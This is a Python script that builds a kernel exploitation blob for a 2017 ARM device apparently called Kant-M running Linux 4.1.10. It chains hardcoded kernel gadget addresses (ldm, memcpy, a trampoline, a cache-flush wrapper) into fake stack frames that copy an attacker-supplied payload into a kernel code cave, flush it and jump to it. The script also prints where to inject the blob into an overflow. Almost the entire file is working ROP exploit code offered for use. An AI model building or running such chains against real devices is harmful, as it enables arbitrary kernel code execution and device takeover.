#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
# Kant-M adaptation; see docs/PROVENANCE.md.
"""Build the calibration-free cave-copy control blob for Kant-M.

The first 40 bytes are consumed by the kernel gadget
  ldm ip,{r2,r3,r4,r7,r8,sb,sl,sp,lr,pc}  @ 0xc051adec
while memcpy (0xc023e740) copies the same source to CAVE-40.  Consequently
source+40 is the copy-window exit frame at CAVE, source+80 the runtime-r1
saver frame, source+108 the coherent-flushed stage-0, source+132 the
flush-wrapper frame, and source+152 the full payload.

Kant-M's copy window (0xc0100904) takes its length from r5, which the ldm
frame does not load.  copy_len is therefore staged through the overflow saved
r5 slot (stream offset 524, with its zero high halfword as the reviewed
terminator) and r6 is produced from the ldm frame's r4 by a 2-instruction
trampoline (0xc0417e58: mov r6,r4; blx r9).  The copy-window exit pops
9 registers (sub sp,fp,#0x24), so the frame layout is:

  CAVE        0xc0008400   copy-window exit frame (9 registers)
  DEST        0xc00083d8   memcpy destination
  STORE_FRAME 0xc0008424   save-r1 epilogue frame
  STAGE0      0xc0008440   coherent-flush stub
  FLUSH_FRAME 0xc0008458   flush-wrapper epilogue frame
  FULL        0xc000846c   payload
  SAVE_IP     0xc0008d00   save-r1 stores the advanced source pointer
  FAKE_SP     0xc0008e00   scratch stack
"""
import argparse
import struct

PROFILES = {
    # 2017 Kant-M (T-KTMAKUC / T-KTMDEUC 1410.1), Linux 4.1.10.
    "kant-m": {
        "ldm_ip": 0xC051ADEC,
        "copy_window": 0xC0100904,   # mov r2,r5 ; mov r1,ip ; mov r0,r6 ; blx r3
        "trampoline": 0xC0417E58,    # mov r6,r4 ; blx r9
        "memcpy": 0xC023E740,
        "save_r1": 0xC00A27B8,       # str r1,[r4] ; sub sp,fp,#0x1c ; ldm ...
        "flush_wrapper": 0xC001254C,  # add r1,r4,#0x1c ; mov r0,r4 ; bl coherent
        "coherent": 0xC001BFBC,
        "save_store_offset": 0,
        "copy_window_dest": "r6",
        "length_src": "overflow_r5",  # copy_len lives in the overflow saved r5
        "frame1_regs": 9,
    },
}

CAVE = 0xC0008400
DEST = CAVE - 40
FAKE_SP = CAVE + 0xA00
SAVE_IP = CAVE + 0x900


def p32(x):
    return struct.pack("<I", x & 0xffffffff)


def words(*xs):
    return b"".join(p32(x) for x in xs)


def layout(p):
    """Frame addresses derived from the copy-window exit register count."""
    store_frame = CAVE + p["frame1_regs"] * 4
    stage0 = store_frame + 7 * 4            # save-r1 exit pops 7 registers
    flush_frame = stage0 + 6 * 4            # stage-0 stub is 6 words
    full = flush_frame + 5 * 4              # flush-wrapper exit pops 5 registers
    return store_frame, stage0, flush_frame, full


def build(profile, payload):
    p = PROFILES[profile]
    store_frame, stage0, flush_frame, full = layout(p)
    copy_len = full - DEST + len(payload)
    copy_len = (copy_len + 3) & ~3

    # copy_len is staged in the overflow r5 slot.  The ldm frame supplies
    # r4 = DEST and r9 = copy window; pc enters the trampoline, which sets
    # r6 = r4 before calling the copy window.
    ldm = words(
        0x41414141,        # r2
        p["memcpy"],       # r3
        DEST,              # r4 -> r6 via the trampoline
        0x42424242,        # r7
        0x43434343,        # r8
        p["copy_window"],  # r9 -> blx target of the trampoline
        0x45454545,        # sl
        FAKE_SP,           # sp
        0x46464646,        # lr
        p["trampoline"],   # pc
    )

    # Source +40 -> CAVE: copy-window exit frame (9 registers).  It saves the
    # post-copy runtime r1 (original ip + copy_len) at SAVE_IP.
    frame1 = words(
        SAVE_IP - p["save_store_offset"],  # r4: store target
        0x47474747,                        # r5
        0x48484848,                        # r6
        0x49494949,                        # r7
        0x4A4A4A4A,                        # r8
        0x4B4B4B4B,                        # r9 (sb)
        store_frame + 0x1c,                # fp -> save-r1 epilogue frame
        FAKE_SP,
        p["save_r1"],
    )

    # Source -> STORE_FRAME: after saving r1, continue to the flush wrapper.
    store_frame_words = words(
        stage0,             # r4: wrapper flush range start
        0x4D4D4D4D, 0x4E4E4E4E, 0x4F4F4F4F,
        flush_frame + 0x14,  # fp -> flush-wrapper epilogue frame
        FAKE_SP,
        p["flush_wrapper"],
    )

    # Source -> STAGE0 (6 words): flush the full stage, then branch to it.
    full_end = full + len(payload)
    stage0_words = words(
        0xE1A00004,        # mov r0,r4
        0xE1A01005,        # mov r1,r5
        0xE59F3004,        # ldr r3,[pc,#4] -> literal at +20
        0xE12FFF33,        # blx r3
        0xE1A0F004,        # mov pc,r4
        p["coherent"],
    )

    # Source -> FLUSH_FRAME: return from the wrapper into STAGE0.
    flush_frame_words = words(
        full,              # r4
        full_end,          # r5
        0x50505050,        # r6
        FAKE_SP,           # sp
        stage0,            # pc
    )

    out = (ldm + frame1 + store_frame_words + stage0_words +
           flush_frame_words + payload)
    if len(out) > copy_len:
        raise AssertionError("cave layout overlaps payload")
    out += b"A" * (copy_len - len(out))
    if len(out) != copy_len:
        raise AssertionError("blob length mismatch")
    return p, copy_len, out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--profile", choices=PROFILES, default="kant-m")
    ap.add_argument("--payload", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    payload = open(a.payload, "rb").read()
    p, copy_len, out = build(a.profile, payload)
    open(a.out, "wb").write(out)
    store_frame, stage0, flush_frame, full = layout(p)
    print(f"wrote {a.out}: {len(out)} bytes; inject at payload offset 1420")
    print(f"  copy_len={copy_len:#x} cave={CAVE:#x} dest={DEST:#x} "
          f"full={full:#x}")
    print(f"  ldm pc={p['trampoline']:#x} -> copy window "
          f"{p['copy_window']:#x} (length from overflow r5)")
    zeros = [i for i in range(0, len(out), 2)
             if struct.unpack_from("<H", out, i)[0] == 0]
    print(f"  blob zero halfwords: {[hex(z) for z in zeros]}")


if __name__ == "__main__":
    main()
